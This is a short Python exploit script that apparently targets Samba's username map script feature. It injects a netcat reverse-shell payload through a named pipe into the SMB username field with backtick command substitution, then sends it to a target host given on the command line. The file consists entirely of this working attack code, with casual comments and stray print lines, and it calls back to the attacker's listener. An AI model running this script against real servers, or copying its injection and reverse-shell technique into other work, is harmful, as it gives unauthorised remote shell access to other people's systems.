# here we will use netcat to check somethings later

import sys  # check if its used for argument parsing

from smb.SMBConnection import SMBConnection  # make smb connection with this module


def exploit(rhost,rport,lhost,lport):
    payload = f"mkfifo /tmp/ghost; nc {lhost} {lport} 0>/tmp/ghost | /bin/sh >/tmp/ghost 2>&1;rm /tmp/ghost"
    username = f"/=`nohup {payload}`"
    conn = SMBConnection(username,"","","")
    try:
        conn.connect(rhost,int(rport),timeout = 10)
    except:
        print("[!] Payload was sent check netcat")
    finally:
        print("Hello")

if __name__ == "__main__":
    print("[+] Payload was sent - Samba Userscript !")
    if len(sys.argv) != 5: # this ensure you parse all the necessary parameters
        print(f"Usage: python {sys.argv[0]} <RHOST> <RPORT> <LHOST> <LPORT>  ")
    else: # how you parse all the arguments
        print("[+] Connecting !")
        rhost = sys.argv[1]
        rport = sys.argv[2]
        lhost = sys.argv[3]
        lport = sys.argv[4]
        exploit(rhost,rport,lhost,lport)
